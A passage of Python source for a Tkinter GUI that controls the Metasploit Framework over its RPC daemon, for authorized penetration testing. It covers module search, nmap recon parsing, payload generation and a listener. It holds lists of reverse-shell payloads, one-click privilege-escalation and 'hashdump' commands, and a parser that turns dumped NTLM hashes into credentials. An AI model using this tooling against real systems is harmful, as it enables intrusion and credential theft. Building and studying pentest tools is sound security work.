#!/usr/bin/env python3
"""Modern Tkinter GUI for the Metasploit Framework, talking to msfrpcd
(Metasploit's MessagePack RPC daemon) via the pymetasploit3 library.

Theme: sv-ttk (Sun Valley / Windows 11 Fluent look).

For use only against systems you are authorized to test (labs, CTFs,
your own pentest engagements).

Setup: see SETUP.md. Quick version:
    1. Start msfrpcd (usually inside WSL/Kali):
         msfrpcd -U msf -P <password> -a 127.0.0.1 -p 55553
    2. pip install -r requirements.txt
    3. python msf_gui.py
"""
import json
import queue
import random
import re
import socket
import subprocess
import threading
import time
import tkinter as tk
import xml.etree.ElementTree as ET
from tkinter import font as tkfont
from tkinter import filedialog, messagebox, scrolledtext, simpledialog, ttk

import sv_ttk
from pymetasploit3.msfrpc import MsfRpcClient, MsfRpcMethod, decode

# RPC "use" calls want the singular type name; module listings live under
# the plural attribute on client.modules. Keep the mapping in one place.
MODULE_TYPES = {
    "exploit": "exploits",
    "auxiliary": "auxiliary",
    "post": "post",
    "payload": "payloads",
    "encoder": "encoders",
    "nop": "nops",
}

# Console-green accent for the "connected" dot and the command preview.
ACCENT = "#4cc2ff"   # sv-ttk dark accent blue
DANGER = "#ff6b6b"   # required-but-missing (paired with text, not color alone)
MUTED = "#9aa0a6"
BG, CARD, EDGE, NEON_GREEN = "#07090d", "#0d1117", "#1b3a52", "#2ecc71"   # login screen
RAIN_CHARS = "01abcdef<>/\\{}[]=+*#"
GLITCH = "!<>-_\\/[]{}=+*^?#01"

# Common reverse payloads for the one-click listener (editable combobox).
COMMON_PAYLOADS = [
    "windows/x64/meterpreter/reverse_tcp",
    "windows/meterpreter/reverse_tcp",
    "windows/x64/meterpreter/reverse_https",
    "linux/x64/meterpreter/reverse_tcp",
    "python/meterpreter/reverse_tcp",
    "php/meterpreter/reverse_tcp",
    "java/meterpreter/reverse_tcp",
    "osx/x64/meterpreter/reverse_tcp",
    "cmd/unix/reverse_bash",
    "generic/shell_reverse_tcp",
]

# One-click post-exploitation commands in the session interaction window.
QUICK_METERPRETER = [
    ("sysinfo", "sysinfo"), ("getuid", "getuid"), ("getpid", "getpid"),
    ("ps", "ps"), ("ipconfig", "ipconfig"), ("pwd", "pwd"), ("ls", "ls"),
    ("getsystem", "getsystem"), ("hashdump", "hashdump"), ("idletime", "idletime"),
]
QUICK_SHELL = [
    ("whoami", "whoami"), ("id", "id"), ("hostname", "hostname"),
    ("uname -a", "uname -a"), ("pwd", "pwd"), ("ls -la", "ls -la"), ("ip a", "ip a"),
]

# Output formats for the payload generator (msfvenom -f) and their file extensions.
FORMATS = [
    "exe", "dll", "elf", "macho", "msi", "raw", "python", "powershell",
    "psh-cmd", "vbscript", "war", "jar", "asp", "aspx", "c", "hex", "base64", "bash",
]
FORMAT_EXT = {
    "exe": "exe", "dll": "dll", "elf": "elf", "macho": "macho", "msi": "msi",
    "raw": "bin", "python": "py", "powershell": "ps1", "psh-cmd": "bat",
    "vbscript": "vbs", "war": "war", "jar": "jar", "asp": "asp", "aspx": "aspx",
    "c": "c", "hex": "txt", "base64": "txt", "bash": "sh",
}

# Well-known TCP ports -> MSF search keyword, for the Recon suggestions step.
PORT_SERVICE = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns", 80: "http",
    110: "pop3", 111: "rpc", 135: "dcerpc", 139: "smb", 143: "imap",
    389: "ldap", 443: "http", 445: "smb", 512: "rexec", 513: "rlogin",
    514: "rsh", 548: "afp", 623: "ipmi", 1099: "java_rmi", 1433: "mssql",
    1521: "oracle", 2049: "nfs", 3306: "mysql", 3389: "rdp", 5432: "postgres",
    5900: "vnc", 5985: "winrm", 6379: "redis", 8080: "http", 8443: "http",
    9200: "elasticsearch", 27017: "mongodb",
}

# Lines look like "192.168.1.10:445 - TCP OPEN" (format varies across versions).
_OPEN_PORT_RE = re.compile(r":(\d{1,5})\s*-\s*TCP OPEN", re.IGNORECASE)


def parse_open_ports(text):
    """Extract open TCP ports from portscan/tcp console output (sorted ints)."""
    ports = {int(m) for m in _OPEN_PORT_RE.findall(text)}
    return sorted(p for p in ports if 1 <= p <= 65535)


_OPEN_PORT_HOST_RE = re.compile(r"(\d+\.\d+\.\d+\.\d+):(\d{1,5})\s*-\s*TCP OPEN", re.IGNORECASE)


def parse_open_ports_by_host(text):
    """Group open TCP ports by host IP from portscan/tcp output (multi-host)."""
    out = {}
    for ip, port in _OPEN_PORT_HOST_RE.findall(text):
        p = int(port)
        if 1 <= p <= 65535:
            out.setdefault(ip, set()).add(p)
    return {ip: sorted(ports) for ip, ports in out.items()}


_HASHDUMP_RE = re.compile(
    r"^([^:\s]+):(\d+):([0-9a-fA-F]{32}):([0-9a-fA-F]{32}):", re.MULTILINE
)


def parse_hashdump(text):
    """Parse 'user:rid:lm:ntlm:::' hashdump lines into credential dicts."""
    return [
        {"user": m.group(1), "rid": m.group(2), "lm": m.group(3), "ntlm": m.group(4)}
        for m in _HASHDUMP_RE.finditer(text)
    ]


# WSL command prefix for nmap; the whole setup runs Metasploit inside WSL/Ubuntu.
NMAP_CMD = ["wsl", "-d", "Ubuntu", "--", "nmap"]

# Exploit reliability ranking -> score, so the best suggestions sort to the top.
RANK_ORDER = {
    "excellent": 7, "great": 6, "good": 5, "normal": 4,
    "average": 3, "low": 2, "manual": 1,
}

# Generic words in an nmap product string that make a poor search term on their own.
_GENERIC_PRODUCT_WORDS = {
    "httpd", "http", "server", "daemon", "smbd", "ftpd", "sshd",
    "service", "rex", "the", "and",
}


def product_terms(product):
    """Pull distinctive search tokens from an nmap product string.
    'Apache httpd 2.4.49' -> ['apache']; 'Microsoft IIS httpd' -> ['microsoft', 'iis']."""
    toks = re.findall(r"[A-Za-z]{3,}", (product or "").lower())
    return [t for t in toks if t not in _GENERIC_PRODUCT_WORDS]


_WIN_HINTS = ("windows", "microsoft", "microsoft-ds", "netbios", "msrpc",
              "ms-sql", "mssql", "rdp", "iis", "ms-wbt", "ms-wbt-server")
_NIX_HINTS = ("linux", "ubuntu", "debian", "samba", "openssh", "apache",
              "nginx", "vsftpd", "unix", "centos", "red hat", "proftpd")


def os_from_name(os_name):
    """Map an msfdb host os_name to our icon key ('windows'/'linux'/'')."""
    s = (os_name or "").lower()
    if "windows" in s:
        return "windows"
    if "linux" in s or "unix" in s:
        return "linux"
    return ""


def guess_os(services):
    """Heuristic OS guess from detected services ('windows' / 'linux' / 'unknown')."""
    blob = " ".join(
        f"{s.get('service', '')} {s.get('product', '')}" for s in services
    ).lower()
    if any(h in blob for h in _WIN_HINTS):
        return "windows"
    if any(h in blob for h in _NIX_HINTS):
        return "linux"
    return "unknown"


def draw_windows(c, cx, cy, s, tag):
    """Draw a 4-pane Windows flag centered at (cx, cy)."""
    side = s * 0.40
    g = s * 0.06
    for ox, oy in ((-side - g / 2, -side - g / 2), (g / 2, -side - g / 2),
                   (-side - g / 2, g / 2), (g / 2, g / 2)):
        c.create_rectangle(cx + ox, cy + oy, cx + ox + side, cy + oy + side,
                           fill="#4cc2ff", outline="", tags=tag)


def draw_linux(c, cx, cy, s, tag):
    """Draw a simplified Tux penguin centered at (cx, cy)."""
    b = s * 0.5
    c.create_oval(cx - b * 0.6, cy - b * 0.9, cx + b * 0.6, cy + b * 0.9,
                  fill="#1b1b1b", outline="#000", tags=tag)
    c.create_oval(cx - b * 0.42, cy - b * 0.1, cx + b * 0.42, cy + b * 0.82,
                  fill="#f2f2f2", outline="", tags=tag)
    c.create_oval(cx - b * 0.42, cy - b * 1.05, cx + b * 0.42, cy - b * 0.25,
                  fill="#1b1b1b", outline="", tags=tag)
    c.create_oval(cx - b * 0.22, cy - b * 0.95, cx - b * 0.06, cy - b * 0.72,
                  fill="#fff", outline="", tags=tag)
    c.create_oval(cx + b * 0.06, cy - b * 0.95, cx + b * 0.22, cy - b * 0.72,
                  fill="#fff", outline="", tags=tag)
    c.create_oval(cx - b * 0.17, cy - b * 0.9, cx - b * 0.09, cy - b * 0.78,
                  fill="#000", outline="", tags=tag)
    c.create_oval(cx + b * 0.09, cy - b * 0.9, cx + b * 0.17, cy - b * 0.78,
                  fill="#000", outline="", tags=tag)
    c.create_polygon(cx - b * 0.12, cy - b * 0.72, cx + b * 0.12, cy - b * 0.72,
                     cx, cy - b * 0.5, fill="#f5a623", outline="", tags=tag)
    c.create_oval(cx - b * 0.35, cy + b * 0.72, cx - b * 0.05, cy + b * 0.95,
                  fill="#f5a623", outline="", tags=tag)
    c.create_oval(cx + b * 0.05, cy + b * 0.72, cx + b * 0.35, cy + b * 0.95,
                  fill="#f5a623", outline="", tags=tag)


def draw_unknown(c, cx, cy, s, tag):
    """Draw a generic monitor with a question mark."""
    w, h = s * 0.85, s * 0.62
    c.create_rectangle(cx - w / 2, cy - h / 2, cx + w / 2, cy + h / 2,
                       fill="#2f2f2f", outline="#777", width=2, tags=tag)
    c.create_text(cx, cy, text="?", fill="#aaa",
                  font=("Segoe UI", int(s * 0.42), "bold"), tags=tag)


def parse_nmap_xml(xml_text):
    """Parse `nmap -sV -oX -` output into open-port service dicts."""
    out = []
    try:
        root = ET.fromstring(xml_text)
    except ET.ParseError:
        return out
    for host in root.findall("host"):
        for port in host.findall("./ports/port"):
            st = port.find("state")
            if st is None or st.get("state") != "open":
                continue
            svc = port.find("service")
            out.append({
                "port": int(port.get("portid")),
                "proto": port.get("protocol", "tcp"),
                "service": (svc.get("name") if svc is not None else "") or "",
                "product": (svc.get("product") if svc is not None else "") or "",
                "version": (svc.get("version") if svc is not None else "") or "",
            })
    return out


def parse_nmap_hosts(xml_text):
    """Parse `nmap -sV -oX -` into per-host records (multi-host aware):
    [{'ip': .., 'services': [{port, proto, service, product, version}]}]."""
    hosts = []
    try:
        root = ET.fromstring(xml_text)
    except ET.ParseError:
        return hosts
    for host in root.findall("host"):
        addr = ""
        for a in host.findall("address"):
            if a.get("addrtype") in ("ipv4", "ipv6"):
                addr = a.get("addr")
                break
        if not addr:
            continue
        services = []
        for port in host.findall("./ports/port"):
            st = port.find("state")
            if st is None or st.get("state") != "open":
                continue
            svc = port.find("service")
            services.append({
                "port": int(port.get("portid")),
                "proto": port.get("protocol", "tcp"),
                "service": (svc.get("name") if svc is not None else "") or "",
                "product": (svc.get("product") if svc is not None else "") or "",
                "version": (svc.get("version") if svc is not None else "") or "",
            })
        if services:
            hosts.append({"ip": addr, "services": services})
    return hosts


def parse_port(s):
    """Return a valid TCP port int, or raise ValueError."""
    p = int(str(s).strip())
    if not 1 <= p <= 65535:
        raise ValueError("port must be between 1 and 65535")
    return p


def local_ip():
    """Best-effort primary LAN IP (sends no packets); 127.0.0.1 on failure."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def local_ips():
    """All local IPv4 addresses, primary guess first, for picking an isolated
    lab NIC that local_ip()'s single default-route guess can't find."""
    ips = []
    primary = local_ip()
    if primary and primary != "127.0.0.1":
        ips.append(primary)
    for src in (
        lambda: [a[4][0] for a in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET)],
        lambda: socket.gethostbyname_ex(socket.gethostname())[2],
    ):
        try:
            for ip in src():
                if ip not in ips:
                    ips.append(ip)
        except Exception:
            pass
    if "127.0.0.1" not in ips:
        ips.append("127.0.0.1")
    return ips


PAYLOAD_IID = "payload:"


def payload_iid(opt):
    return PAYLOAD_IID + opt


def parse_opt_iid(iid):
    if iid.startswith(PAYLOAD_IID):
        return True, iid[len(PAYLOAD_IID):]
    return False, iid


def filter_modules(names, term):
    """Case-insensitive substring filter, capped so the Listbox stays usable."""
    term = (term or "").lower()
    matches = [n for n in names if term in n.lower()] if term else list(names)
    return matches[:500]


def build_commands(module_type, fullname, runoptions, payload):
    """Build the msfconsole-equivalent command list for the preview pane.

    Shows exactly what the user has set — this is the 'set RHOSTS / set LHOST'
    view they asked for, kept honest against runoptions (no guessing).
    """
    name = fullname.split("/", 1)[1] if fullname.startswith(module_type + "/") else fullname
    lines = [f"use {module_type}/{name}"]
    if module_type == "exploit" and payload:
        lines.append(f"set PAYLOAD {payload}")
    for k, v in sorted(runoptions.items()):
        if v not in (None, ""):
            lines.append(f"set {k} {v}")
    lines.append("exploit" if module_type == "exploit" else "run")
    return lines


def diff_jobs(old, new, old_session_ids, new_session_ids):
    """Given the previous and current {job_id: name} maps and session-id lists,
    return [(job_id, name, outcome)] for every job that disappeared between old and new.
    outcome is "session opened" if any session id is new this tick, else "ended" —
    # ponytail: same-tick heuristic, can't attribute a specific session to a specific
    # job from this API; upgrade path would need msfrpcd to expose job->session linkage.
    """
    new_sessions = set(new_session_ids) - set(old_session_ids)
    ended = []
    for jid, name in old.items():
        if jid not in new:
            ended.append((jid, name, "session opened" if new_sessions else "ended"))
    return ended


def reader_backoff(consecutive_failures, max_failures=5):
    """Retry policy for _console_reader: short nap while failures are few,
    give up (permanently) past max_failures so a dead RPC connection doesn't
    spin the thread forever."""
    if consecutive_failures >= max_failures:
        return False, 0
    return True, 1.0


class MsfGui(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("Metasploit GUI")
        self.geometry("1200x780")
        self.minsize(1000, 640)
        sv_ttk.set_theme("dark")
        # sv-ttk applies its colours (incl. tk_setPalette for plain tk widgets) in
        # its Tcl proc configure_colors, run on <<ThemeChanged>> — which only fires
        # if ttk widgets exist. The login screen is pure tk, so call it directly or
        # the main UI stays light.
        self.tk.call("configure_colors")

        self.client = None
        self.has_db = False
        self.console_id = None
        self.console_q = queue.Queue()
        self._cur_module = None
        self._cur_payload = None
        self._cur_payload_name = ""

        self.f_title = tkfont.Font(family="Segoe UI", size=16, weight="bold")
        self.f_sub = tkfont.Font(family="Segoe UI", size=10)
        self.f_mono = tkfont.Font(family="Consolas", size=10)

        # Custom styles layered on top of sv-ttk.
        style = ttk.Style()
        style.configure("Muted.TLabel", foreground=MUTED)
        style.configure("Danger.TLabel", foreground=DANGER)
        style.configure("Rank.TLabel", foreground=ACCENT, font=("Segoe UI", 9, "bold"))
        style.configure("Header.TLabel", font=("Segoe UI", 16, "bold"))

        self._install_clipboard_keys()
        self._build_connect_tab()

    def _install_clipboard_keys(self):
        """Make Ctrl+C/V/X/A work regardless of keyboard layout.

        Tk binds <<Paste>> to the 'v' *keysym*; with a non-Latin layout active
        (e.g. Greek), Ctrl+V yields a different keysym and paste silently fails.
        We handle it by physical keycode instead. On a Latin layout Tk's own
        more-specific <Control-v> binding wins, so paste isn't fired twice."""
        actions = {67: "<<Copy>>", 86: "<<Paste>>", 88: "<<Cut>>", 65: "<<SelectAll>>"}

        def handler(event):
            if not (event.state & 0x0004):   # Control not held
                return None
            virtual = actions.get(event.keycode)
            if virtual:
                try:
                    event.widget.event_generate(virtual)
                except Exception:
                    pass
                return "break"
            return None

        for cls in ("TEntry", "Entry", "Text"):
            self.bind_class(cls, "<Control-KeyPress>", handler, add="+")

    # ---------- Connect ----------
    def _build_connect_tab(self):
        self._login_alive, self._login_jobs = True, {}
        self.connect_frame = fr = tk.Frame(self, bg=BG)
        fr.place(relx=0, rely=0, relwidth=1, relheight=1)
        self._bg = cv = tk.Canvas(fr, bg=BG, highlightthickness=0)
        cv.pack(fill="both", expand=True)
        card = tk.Frame(cv, bg=CARD, highlightthickness=1, highlightbackground=EDGE, padx=36, pady=24)
        self._card_win = cv.create_window(0, 0, window=card)
        mono = lambda size, bold=False: ("Consolas", size, "bold") if bold else ("Consolas", size)

        # emblem + title
        self._emb = tk.Canvas(card, width=120, height=120, bg=CARD, highlightthickness=0)
        self._emb.pack()
        self._draw_emblem()
        self._title = "METASPLOIT GUI"
        self._title_lbl = tk.Label(card, text="", font=mono(18, True), fg=ACCENT, bg=CARD)
        self._title_lbl.pack(pady=(8, 0))
        tk.Label(card, text="connect to msfrpcd", font=mono(9), fg=MUTED, bg=CARD).pack(pady=(0, 14))

        # fields
        form = tk.Frame(card, bg=CARD)
        form.pack()
        self.vars = {}
        for i, (label, default) in enumerate(
            [("Host", "127.0.0.1"), ("Port", "55553"), ("User", "msf"), ("Password", "")]
        ):
            tk.Label(form, text=label.upper(), font=mono(9), fg=MUTED, bg=CARD).grid(
                row=2 * i, column=0, sticky="w", pady=(6, 2))
            var = self.vars[label] = tk.StringVar(value=default)
            tk.Entry(form, textvariable=var, width=30, font=mono(11), bg="#0b1016", fg="#c9f7d9",
                     insertbackground=NEON_GREEN, relief="flat", highlightthickness=1,
                     highlightbackground=EDGE, highlightcolor=ACCENT,
                     show="•" if label == "Password" else "").grid(row=2 * i + 1, column=0, ipady=4)

        self.ssl_var = tk.BooleanVar(value=True)
        tk.Checkbutton(card, text="SSL (msfrpcd default)", variable=self.ssl_var, bg=CARD, fg=MUTED,
                       selectcolor="#0b1016", activebackground=CARD, activeforeground=ACCENT,
                       font=mono(9), highlightthickness=0).pack(anchor="w", pady=(10, 0))
        self.status_lbl = tk.Label(card, text="", fg=DANGER, bg=CARD, font=mono(9), wraplength=320)
        self.status_lbl.pack(pady=8)

        # connect button: hover glow + "scale" (pady bump), press = darker; ignored while disabled
        self.connect_btn = b = tk.Button(
            card, text="CONNECT ▸", command=self._connect, relief="flat", bd=0, font=mono(11, True),
            bg=CARD, fg=ACCENT, activebackground=ACCENT, activeforeground=BG, highlightthickness=1,
            highlightbackground=ACCENT, cursor="hand2", disabledforeground=MUTED, pady=6)
        b.pack(fill="x")
        live = lambda: str(b["state"]) == "normal"
        b.bind("<Enter>", lambda e: live() and b.config(bg=ACCENT, fg=BG, pady=8))
        b.bind("<Leave>", lambda e: live() and b.config(bg=CARD, fg=ACCENT, pady=6))
        b.bind("<ButtonPress-1>", lambda e: live() and b.config(bg="#2a8fc4"))
        b.bind("<ButtonRelease-1>", lambda e: live() and b.config(bg=ACCENT))
        self.bind("<Return>", lambda e: self._connect())

        # Lifecycle: _connect destroys connect_frame -> canvas <Destroy> -> every loop is cancelled.
        cv.bind("<Destroy>", self._stop_login_anims)
        cv.bind("<Configure>", self._on_login_resize)
        self._rain, self._rain_w = {}, 0
        self._ang, self._blink, self._tt_n, self._tt_g, self._tt_wait = 0.0, 0, 0, 0, 0
        self._animate_rain()
        self._animate_emblem()
        self._animate_title()

    def _login_after(self, name, ms, fn):
        self._login_jobs[name] = self.after(ms, fn)

    def _stop_login_anims(self, event=None):
        if event is not None and event.widget is not self._bg:
            return
        self._login_alive = False
        for job in self._login_jobs.values():
            try:
                self.after_cancel(job)
            except tk.TclError:
                pass
        self._login_jobs.clear()

    def _draw_emblem(self):
        c, box = self._emb, lambda r: (60 - r, 60 - r, 60 + r, 60 + r)
        self._arcs = []
        for glow in (True, False):          # glow pass first (wider, dark), then the real ring
            for i in range(4):
                col = "#0d2a40" if glow else (DANGER if i == 2 else ACCENT)
                a = c.create_arc(box(50), start=i * 90, extent=66, style="arc", outline=col,
                                 width=11 if glow else 5)
                self._arcs.append((a, i * 90))
        c.create_oval(box(36), outline="#a8dcff", width=1)
        c.create_text(48, 60, text=">", font=("Consolas", 28, "bold"), fill=NEON_GREEN)
        self._cursor = c.create_text(72, 66, text="_", font=("Consolas", 24, "bold"), fill=NEON_GREEN)

    def _animate_rain(self):
        if not self._login_alive:
            return
        h = self._bg.winfo_height()
        for item, info in self._rain.items():
            self._bg.move(item, 0, info[0])
            x, y = self._bg.coords(item)
            if y > h:    # off-screen: recycle at top with new chars/speed
                n = random.randint(8, 14)
                self._bg.itemconfig(item, text="\n".join(random.choices(RAIN_CHARS, k=n)))
                self._bg.coords(item, x, -n * 14)
                info[0] = random.uniform(1.5, 4)
        self._login_after("rain", 50, self._animate_rain)

    def _animate_emblem(self):
        if not self._login_alive:
            return
        self._ang = (self._ang + 1.2) % 360
        for a, base in self._arcs:
            self._emb.itemconfig(a, start=(base + self._ang) % 360)
        self._blink = (self._blink + 1) % 26        # ~500 ms per phase at 40 ms/tick
        self._emb.itemconfig(self._cursor, state="normal" if self._blink < 13 else "hidden")
        self._login_after("emblem", 40, self._animate_emblem)

    def _animate_title(self):
        if not self._login_alive:
            return
        t, n = self._title, self._tt_n
        if n < len(t):
            # reveal: first n chars real, the rest random glyphs; one more char each tick
            self._tt_n += 1
            s = t[:n] + "".join(c if c == " " else random.choice(GLITCH) for c in t[n:])
        elif self._tt_g:                            # glitch flicker: 2 chars swapped for 3 frames
            self._tt_g -= 1
            s = t
            if self._tt_g:
                chars = list(t)
                for i in random.sample(range(len(t)), 2):
                    chars[i] = random.choice(GLITCH)
                s = "".join(chars)
        else:
            s = t
            self._tt_wait += 1
            if self._tt_wait > random.randint(45, 90):   # every ~3-6 s at 70 ms/tick
                self._tt_wait, self._tt_g = 0, 4
        self._title_lbl.config(text=s)
        self._login_after("title", 70, self._animate_title)

    def _on_login_resize(self, event):
        self._bg.coords(self._card_win, event.width / 2, event.height / 2)
        if event.width == self._rain_w:
            return
        self._rain_w = event.width
        self._bg.delete("rain")
        self._rain = {}
        for x in range(9, event.width, 18):
            n = random.randint(8, 14)
            item = self._bg.create_text(
                x, random.randint(-300, event.height), anchor="n", tags="rain", font=("Consolas", 10),
                fill=random.choice(["#0f3d26"] * 5 + ["#1f6f45"]),
                text="\n".join(random.choices(RAIN_CHARS, k=n)))
            self._rain[item] = [random.uniform(1.5, 4)]
        self._bg.tag_lower("rain")

    def _connect(self):
        self.connect_btn.config(text="Connecting…", state="disabled", bg=CARD, pady=6)  # drop hover glow so the label stays readable
        self.update_idletasks()
        try:
            self.client = MsfRpcClient(
                self.vars["Password"].get(),
                server=self.vars["Host"].get(),
                port=int(self.vars["Port"].get()),
                username=self.vars["User"].get(),
                ssl=self.ssl_var.get(),
            )
            self.version = self.client.core.version
        except Exception as e:
            self.status_lbl.config(text=f"Connection failed: {e}")
            self.connect_btn.config(text="CONNECT ▸", state="normal")
            return
        try:
            self.client.db.workspaces.list
            self.has_db = True
        except Exception:
            self.has_db = False
        self.unbind("<Return>")
        self.connect_frame.destroy()
        self._build_main_ui()

    # ---------- Main UI ----------
    def _build_main_ui(self):
        bar = ttk.Frame(self, padding=(14, 10))
        bar.pack(fill="x")
        ttk.Label(bar, text="Metasploit", font=("Segoe UI", 13, "bold")).pack(side="left")
        host = f"{self.vars['Host'].get()}:{self.vars['Port'].get()}"
        ver = self.version.get("version", "")
        dot = tk.Canvas(bar, width=10, height=10, highlightthickness=0, bg=self["bg"])
        dot.create_oval(1, 1, 9, 9, fill="#2ecc71", outline="")
        ttk.Label(bar, text=f"  Framework {ver}", style="Muted.TLabel").pack(side="right")
        ttk.Label(bar, text=f"Connected  {host}", style="Muted.TLabel").pack(side="right")
        dot.pack(side="right", padx=(0, 2))

        self.nb = ttk.Notebook(self)
        self.nb.bind("<<NotebookTabChanged>>", self._on_tab_changed)
        self.nb.pack(fill="both", expand=True, padx=12, pady=(0, 12))
        self._hosts = {}        # ip -> {services, os, owned}
        self._host_pos = {}     # ip -> (cx, cy)
        self._sel_host = None
        self._build_modules_tab()
        self._build_recon_tab()
        self._build_targets_tab()
        self._build_console_tab()
        self._build_sessions_tab()
        self._build_listener_tab()
        self._build_payloadgen_tab()
        self._build_loot_tab()
        self._build_jobs_tab()
        self.after(200, self._poll_console)
        self.after(1000, self._refresh_sessions)
        self.after(1000, self._refresh_jobs)

    def _on_tab_changed(self, event=None):
        if self.nb.select() == str(self.jobs_tab):
            self.nb.tab(self.jobs_tab, text="  Jobs  ")

    # ---------- Modules tab ----------
    def _build_modules_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Modules  ")
        self.modules_tab = tab

        paned = ttk.PanedWindow(tab, orient="horizontal")
        paned.pack(fill="both", expand=True)

        # ----- Left: browser -----
        left = ttk.Frame(paned, padding=(0, 0, 10, 0))
        paned.add(left, weight=0)

        row = ttk.Frame(left)
        row.pack(fill="x", pady=(0, 8))
        self.mod_type = tk.StringVar(value="exploit")
        type_cb = ttk.Combobox(
            row, textvariable=self.mod_type, values=list(MODULE_TYPES),
            width=11, state="readonly",
        )
        type_cb.pack(side="left")
        type_cb.bind("<<ComboboxSelected>>", lambda e: self._list_modules())

        self.mod_search = tk.StringVar()
        se = ttk.Entry(row, textvariable=self.mod_search)
        se.pack(side="left", fill="x", expand=True, padx=(8, 0))
        se.bind("<Return>", lambda e: self._list_modules())
        se.bind("<KeyRelease>", self._debounced_search)
        self.deep_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(
            row, text="Deep", variable=self.deep_var, command=self._list_modules
        ).pack(side="left", padx=(8, 0))

        listwrap = ttk.Frame(left)
        listwrap.pack(fill="both", expand=True)
        self.mod_list = tk.Listbox(
            listwrap, width=42, activestyle="none", borderwidth=0,
            highlightthickness=0, font=self.f_sub,
        )
        self.mod_list.pack(side="left", fill="both", expand=True)
        sb = ttk.Scrollbar(listwrap, command=self.mod_list.yview)
        sb.pack(side="right", fill="y")
        self.mod_list.config(yscrollcommand=sb.set)
        self.mod_list.bind("<<ListboxSelect>>", self._on_module_select)

        self.mod_count = ttk.Label(left, text="", style="Muted.TLabel")
        self.mod_count.pack(anchor="w", pady=(6, 0))

        # ----- Right: detail -----
        right = ttk.Frame(paned, padding=(10, 0, 0, 0))
        paned.add(right, weight=1)

        self.mod_name = ttk.Label(right, text="Select a module", style="Header.TLabel")
        self.mod_name.pack(anchor="w")
        self.mod_rank = ttk.Label(right, text="", style="Rank.TLabel")
        self.mod_rank.pack(anchor="w")
        self.mod_desc = ttk.Label(right, text="", style="Muted.TLabel", wraplength=640, justify="left")
        self.mod_desc.pack(anchor="w", pady=(4, 10), fill="x")

        ttk.Label(right, text="OPTIONS", style="Muted.TLabel").pack(anchor="w")
        opt_wrap = ttk.Frame(right)
        opt_wrap.pack(fill="both", expand=True, pady=(2, 6))
        self.opt_tree = ttk.Treeview(
            opt_wrap, columns=("name", "value", "req", "desc"),
            show="headings", selectmode="browse",
        )
        for col, txt, w, anchor in (
            ("name", "Name", 150, "w"),
            ("value", "Setting", 180, "w"),
            ("req", "Required", 85, "w"),
            ("desc", "Description", 320, "w"),
        ):
            self.opt_tree.heading(col, text=txt)
            self.opt_tree.column(col, width=w, anchor=anchor, stretch=(col == "desc"))
        self.opt_tree.tag_configure("missing", foreground=DANGER)
        self.opt_tree.tag_configure("payload", foreground=ACCENT)
        self.opt_tree.pack(side="left", fill="both", expand=True)
        osb = ttk.Scrollbar(opt_wrap, command=self.opt_tree.yview)
        osb.pack(side="right", fill="y")
        self.opt_tree.config(yscrollcommand=osb.set)
        self.opt_tree.bind("<Double-1>", self._edit_option)

        self.adv_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(
            right, text="Show advanced options", variable=self.adv_var,
            command=self._refresh_options,
        ).pack(anchor="w")

        # Payload row (exploit only)
        self.payload_row = ttk.Frame(right)
        ttk.Label(self.payload_row, text="Payload").pack(side="left")
        self.payload_var = tk.StringVar()
        self.payload_cb = ttk.Combobox(self.payload_row, textvariable=self.payload_var)
        self.payload_cb.pack(side="left", fill="x", expand=True, padx=(8, 0))
        self.payload_cb.bind("<<ComboboxSelected>>", self._on_payload_select)
        self.payload_cb.bind("<FocusOut>", self._on_payload_select)
        self.payload_cb.bind("<KeyRelease>", lambda e: self._update_preview())

        # Command preview
        ttk.Label(right, text="COMMANDS", style="Muted.TLabel").pack(anchor="w", pady=(8, 0))
        self.cmd_preview = tk.Text(
            right, height=5, font=self.f_mono, borderwidth=0,
            highlightthickness=0, padx=10, pady=8, state="disabled",
        )
        self.cmd_preview.pack(fill="x", pady=(2, 8))

        runrow = ttk.Frame(right)
        runrow.pack(fill="x")
        self.run_btn = ttk.Button(
            runrow, text="▶  Run", style="Accent.TButton",
            command=self._run_module, state="disabled",
        )
        self.run_btn.pack(side="left", ipady=3, ipadx=8)
        self.missing_lbl = ttk.Label(runrow, text="", style="Danger.TLabel")
        self.missing_lbl.pack(side="left", padx=12)

        self._search_job = None
        self._results = None
        self._list_modules()

    def _debounced_search(self, event):
        if event.keysym in ("Return", "Up", "Down"):
            return
        if self._search_job:
            self.after_cancel(self._search_job)
        self._search_job = self.after(250, self._list_modules)

    def _list_modules(self):
        term = self.mod_search.get().strip()
        self.mod_list.delete(0, "end")
        if self.deep_var.get() and term:
            # MSF search: matches names, descriptions and CVEs across all types.
            try:
                results = self.client.modules.search(term)
            except Exception as e:
                messagebox.showerror("Search failed", str(e))
                return
            self._results = []
            for r in results[:500]:
                full = r.get("fullname", "")
                if "/" not in full:
                    continue
                t, name = full.split("/", 1)
                rank = r.get("rank", "")
                date = r.get("disclosuredate") or ""
                disp = f"{full}   ({rank}{', ' + date if date else ''})"
                self._results.append((t, name))
                self.mod_list.insert("end", disp)
            more = " (first 500)" if len(results) > 500 else ""
            self.mod_count.config(text=f"{len(self._results)} results for '{term}' • all types{more}")
        else:
            self._results = None
            mtype = self.mod_type.get()
            try:
                names = getattr(self.client.modules, MODULE_TYPES[mtype])
            except Exception as e:
                messagebox.showerror("Error listing modules", str(e))
                return
            shown = filter_modules(names, term)
            for n in shown:
                self.mod_list.insert("end", n)
            extra = " (showing first 500)" if len(shown) == 500 else ""
            self.mod_count.config(text=f"{len(shown)} of {len(names)} modules{extra}")

    def _on_module_select(self, event):
        sel = self.mod_list.curselection()
        if not sel:
            return
        if self._results is not None:  # deep-search mode: row carries its own type
            mtype, name = self._results[sel[0]]
            self.mod_type.set(mtype)
        else:
            mtype = self.mod_type.get()
            name = self.mod_list.get(sel[0])
        self._load_module(mtype, name)

    def _load_module(self, mtype, name):
        """Load a module into the detail/options panel. Shared by the Modules
        list, deep search, and the Recon tab's 'Use module' action."""
        try:
            mod = self.client.modules.use(mtype, name)
        except Exception as e:
            messagebox.showerror("Error loading module", str(e))
            return
        self._cur_module = mod
        self.mod_name.config(text=f"{mtype}/{name}")
